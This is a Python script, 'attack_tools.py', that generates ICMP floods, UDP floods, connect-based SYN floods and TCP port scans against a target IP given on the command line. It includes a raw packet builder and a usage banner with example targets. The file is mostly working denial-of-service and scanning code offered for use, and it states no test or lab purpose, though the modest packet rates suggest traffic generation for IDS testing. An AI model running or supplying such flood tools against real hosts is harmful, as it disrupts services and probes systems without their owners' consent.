#!/usr/bin/env python3
"""
attack_tools.py - Simple attack generation scripts
No external dependencies (hping3, nmap, etc.)
Usage: python3 attack_tools.py [attack_type] [target_ip]
"""

import socket
import struct
import random
import sys
import time
from threading import Thread


class AttackGenerator:
    def __init__(self, target_ip, target_port=80):
        self.target_ip = target_ip
        self.target_port = target_port
        self.packets_sent = 0
        
    def icmp_flood(self, duration=10, pps=200):
        """ICMP Echo Request flood"""
        print(f"🚀 Starting ICMP flood to {self.target_ip} for {duration}s at {pps} pps")
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1024*1024)
        except PermissionError:
            print("❌ Error: Need root/sudo for raw sockets")
            return
        
        # ICMP Echo Request packet
        icmp_type = 8  # Echo Request
        icmp_code = 0
        icmp_checksum = 0
        icmp_id = random.randint(1, 65535)
        icmp_seq = 1
        
        start_time = time.time()
        interval = 1.0 / pps
        
        while time.time() - start_time < duration:
            # Create ICMP header
            header = struct.pack('!BBHHH', icmp_type, icmp_code, icmp_checksum, 
                               icmp_id, icmp_seq)
            data = b'A' * 56  # Payload
            
            # Calculate checksum
            checksum = self._calculate_checksum(header + data)
            header = struct.pack('!BBHHH', icmp_type, icmp_code, checksum, 
                               icmp_id, icmp_seq)
            
            packet = header + data
            
            try:
                sock.sendto(packet, (self.target_ip, 0))
                self.packets_sent += 1
                icmp_seq += 1
                
                if self.packets_sent % 100 == 0:
                    print(f"  Sent {self.packets_sent} ICMP packets...")
                
                time.sleep(interval)
            except Exception as e:
                print(f"Error: {e}")
                break
        
        sock.close()
        print(f"✓ ICMP flood complete: {self.packets_sent} packets sent")
    
    def udp_flood(self, duration=10, pps=200, packet_size=1024):
        """UDP flood attack"""
        print(f"🚀 Starting UDP flood to {self.target_ip}:{self.target_port} for {duration}s at {pps} pps")
        
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1024*1024)
        
        data = b'X' * packet_size
        start_time = time.time()
        interval = 1.0 / pps
        
        while time.time() - start_time < duration:
            try:
                sock.sendto(data, (self.target_ip, self.target_port))
                self.packets_sent += 1
                
                if self.packets_sent % 100 == 0:
                    print(f"  Sent {self.packets_sent} UDP packets...")
                
                time.sleep(interval)
            except Exception as e:
                print(f"Error: {e}")
                break
        
        sock.close()
        print(f"✓ UDP flood complete: {self.packets_sent} packets sent")
    
    def syn_flood(self, duration=10, pps=100):
        """TCP SYN flood attack - using multiple connections"""
        print(f"🚀 Starting SYN flood to {self.target_ip}:{self.target_port} for {duration}s at {pps} pps")
        
        start_time = time.time()
        interval = 1.0 / pps
        
        while time.time() - start_time < duration:
            # Use regular socket to generate SYN packets
            # Each connect() sends a SYN, then we close without completing handshake
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.01)  # Very short timeout
                
                # Try to connect (sends SYN)
                try:
                    sock.connect((self.target_ip, self.target_port))
                except (socket.timeout, ConnectionRefusedError, OSError):
                    pass  # Expected - we don't care about the result
                
                sock.close()
                self.packets_sent += 1
                
                if self.packets_sent % 50 == 0:
                    print(f"  Sent {self.packets_sent} SYN packets...")
                
                time.sleep(interval)
            except Exception as e:
                print(f"Error: {e}")
                continue
        
        print(f"✓ SYN flood complete: {self.packets_sent} packets sent")
    
    def port_scan(self, port_range=(1, 100), delay=0.01):
        """Simple TCP SYN port scan"""
        print(f"🚀 Starting port scan on {self.target_ip} ports {port_range[0]}-{port_range[1]}")
        
        for port in range(port_range[0], port_range[1] + 1):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.01)
                
                # Try to connect (sends SYN)
                try:
                    sock.connect((self.target_ip, port))
                except (socket.timeout, ConnectionRefusedError, OSError):
                    pass  # Expected
                
                sock.close()
                self.packets_sent += 1
                
                if self.packets_sent % 20 == 0:
                    print(f"  Scanned {self.packets_sent} ports...")
                
                time.sleep(delay)
            except Exception as e:
                print(f"Error: {e}")
                continue
        
        print(f"✓ Port scan complete: {self.packets_sent} ports scanned")
    
    def _build_syn_packet(self, src_ip, src_port, dst_ip, dst_port):
        """Build a TCP SYN packet"""
        # IP Header
        ip_ihl = 5
        ip_ver = 4
        ip_tos = 0
        ip_tot_len = 40  # IP header (20) + TCP header (20)
        ip_id = random.randint(1, 65535)
        ip_frag_off = 0
        ip_ttl = 64
        ip_proto = socket.IPPROTO_TCP
        ip_check = 0
        ip_saddr = socket.inet_aton(src_ip)
        ip_daddr = socket.inet_aton(dst_ip)
        
        ip_ihl_ver = (ip_ver << 4) + ip_ihl
        ip_header = struct.pack('!BBHHHBBH4s4s',
                               ip_ihl_ver, ip_tos, ip_tot_len, ip_id, ip_frag_off,
                               ip_ttl, ip_proto, ip_check, ip_saddr, ip_daddr)
        
        # TCP Header
        tcp_source = src_port
        tcp_dest = dst_port
        tcp_seq = random.randint(0, 4294967295)
        tcp_ack_seq = 0
        tcp_doff = 5  # 4-bit field, size of TCP header (5 * 4 = 20 bytes)
        tcp_flags = 0x02  # SYN flag
        tcp_window = socket.htons(5840)
        tcp_check = 0
        tcp_urg_ptr = 0
        
        tcp_offset_res = (tcp_doff << 4)
        tcp_header = struct.pack('!HHLLBBHHH',
                                tcp_source, tcp_dest, tcp_seq, tcp_ack_seq,
                                tcp_offset_res, tcp_flags, tcp_window, tcp_check, tcp_urg_ptr)
        
        # Pseudo header for checksum
        psh_saddr = ip_saddr
        psh_daddr = ip_daddr
        psh_reserved = 0
        psh_protocol = socket.IPPROTO_TCP
        psh_tcp_len = len(tcp_header)
        
        psh = struct.pack('!4s4sBBH', psh_saddr, psh_daddr, psh_reserved, psh_protocol, psh_tcp_len)
        psh = psh + tcp_header
        
        tcp_check = self._calculate_checksum(psh)
        tcp_header = struct.pack('!HHLLBBH',
                                tcp_source, tcp_dest, tcp_seq, tcp_ack_seq,
                                tcp_offset_res, tcp_flags, tcp_window)
        tcp_header += struct.pack('H', tcp_check) + struct.pack('!H', tcp_urg_ptr)
        
        return ip_header + tcp_header
    
    def _calculate_checksum(self, data):
        """Calculate Internet Checksum"""
        s = 0
        for i in range(0, len(data), 2):
            if i + 1 < len(data):
                w = (data[i] << 8) + data[i + 1]
            else:
                w = data[i] << 8
            s = s + w
        
        s = (s >> 16) + (s & 0xffff)
        s = s + (s >> 16)
        s = ~s & 0xffff
        
        return s


def main():
    if len(sys.argv) < 3:
        print("""
Usage: python3 attack_tools.py [attack_type] [target_ip] [options]

Attack Types:
  icmp      - ICMP flood
  udp       - UDP flood
  syn       - TCP SYN flood
  scan      - Port scan

Examples:
  python3 attack_tools.py icmp 10.0.0.1
  python3 attack_tools.py udp 10.0.0.1
  python3 attack_tools.py syn 10.0.0.1
  python3 attack_tools.py scan 10.0.0.1

Note: Requires root/sudo for ICMP, SYN, and port scan attacks
""")
        sys.exit(1)
    
    attack_type = sys.argv[1].lower()
    target_ip = sys.argv[2]
    
    attacker = AttackGenerator(target_ip)
    
    if attack_type == 'icmp':
        attacker.icmp_flood(duration=15, pps=200)
    elif attack_type == 'udp':
        attacker.udp_flood(duration=15, pps=200, packet_size=1024)
    elif attack_type == 'syn':
        attacker.syn_flood(duration=15, pps=100)
    elif attack_type == 'scan':
        attacker.port_scan(port_range=(1, 100), delay=0.01)
    else:
        print(f"Unknown attack type: {attack_type}")
        sys.exit(1)


if __name__ == '__main__':
    main()
